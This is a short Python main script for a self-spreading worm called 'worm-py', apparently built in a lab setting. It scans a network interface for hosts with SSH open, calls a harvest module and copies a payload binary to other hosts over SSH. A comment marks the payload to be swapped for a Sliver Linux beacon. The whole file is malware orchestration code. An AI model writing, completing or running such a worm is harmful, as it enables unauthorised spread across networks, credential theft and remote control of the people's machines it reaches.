#!/usr/bin/env python3
import sys
from pathlib import Path

from modules import discover, harvest, spread_ssh
import config

HERE = Path(__file__).parent


def main() -> int:
    print("[worm-py] phase 1+2 — WSL seed mode")

    hosts = discover.run(config.LAB_IFACE)
    live = [h for h in hosts if h.get("ssh_open")]
    print(f"[worm-py] live ssh hosts: {len(live)}")

    harvest.run()

    # FILL: point at the real payload
    # - phase 3: payloads/beacon386.elf   (sliver linux 386 beacon)
    # - phase 2 stub: payloads/stub386
    self_bin = str((HERE / "payloads" / "stub386").resolve())
    if not Path(self_bin).is_file():
        print(f"[worm-py] payload missing: {self_bin}", file=sys.stderr)
        return 1

    spread_ssh.run(self_bin)
    return 0


if __name__ == "__main__":
    sys.exit(main())